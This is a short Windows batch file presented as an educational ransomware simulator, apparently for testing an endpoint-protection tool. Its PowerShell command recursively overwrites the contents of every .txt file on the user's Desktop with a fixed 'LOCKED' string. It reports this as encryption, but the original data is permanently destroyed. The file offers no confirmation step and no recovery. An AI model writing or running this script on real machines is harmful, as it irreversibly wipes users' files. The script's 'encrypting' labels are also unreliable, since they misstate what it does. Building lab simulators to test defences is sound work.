@echo off
title Realistic Ransomware Encryptor Simulator
echo ==========================================================
echo    RANSOMWARE SIMULATOR (EDUCATIONAL / TEST LAB ONLY)
echo    Scanning and encrypting files across user paths...
echo ==========================================================

powershell -Command "Get-ChildItem -Path '%USERPROFILE%\Desktop' -Recurse -Filter '*.txt' | Where-Object { $_.FullName -notlike '*ransomguard*' } | ForEach-Object { Write-Host 'Encrypting:' $_.FullName -ForegroundColor Red; Set-Content -Path $_.FullName -Value 'LOCKED_BY_RANSOMWARE_ENCRYPTED_AES256'; Start-Sleep -Milliseconds 450 }"

echo ==========================================================
echo [!] Attack finished or intercepted by EDR!
echo ==========================================================
pause
